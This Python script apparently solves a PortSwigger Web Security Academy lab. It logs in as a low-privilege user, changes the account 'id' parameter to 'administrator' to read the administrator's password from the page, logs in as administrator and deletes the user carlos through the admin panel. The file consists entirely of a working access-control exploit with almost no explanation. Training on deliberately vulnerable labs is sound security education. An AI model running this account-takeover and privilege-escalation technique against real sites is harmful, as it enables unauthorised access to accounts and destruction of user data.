import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

session = requests.Session()

base_url = input("Enter lab URL: ")
# base_url = "https://0a7600060402e0d3823aa1c900d1007d.web-security-academy.net/"

login_endpoint = "login"

login_url = urljoin(base_url, login_endpoint)

response = session.get(login_url)

soup = BeautifulSoup(response.text, "html.parser")

csrf = soup.find("input", {"name": "csrf"})["value"]

data = {
    "username": "wiener",
    "password": "peter",
    "csrf": csrf
}
print("=" * 60)
print("Logging in as wiener")
response = session.post(login_url, data=data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

print("Changing id parameter from wiener to administrator")
my_account_url = 'my-account?id=administrator'
response = session.get(urljoin(base_url, my_account_url))
print(f"Status Code: {response.status_code}")
print("=" * 60)

print("Getting administrator password from account panel")
# print(response.text)
soup = BeautifulSoup(response.text, "html.parser")
password = soup.find("input", {"name": "password"})["value"]
print(f"Administrator Password: {password}")
print("=" * 60)

response = session.get(login_url)

soup = BeautifulSoup(response.text, "html.parser")

csrf = soup.find("input", {"name": "csrf"})["value"]

administrator_data = {
    "username": "administrator",
    "password": password,
    "csrf": csrf
}

print("Logging in as administrator")
response = session.post(login_url, data=administrator_data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

print("Accessing Admin Panel")
response = session.get(urljoin(base_url, '/admin'))
print(f"Status Code: {response.status_code}")
print("=" * 60)

print("Getting carlos delete link")
soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

response = session.get(urljoin(base_url, carlos_delete_link))

if "User deleted successfully!" in response.text:
    print("[+] User deleted successfully")
else:
    print("[-] User deletion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)
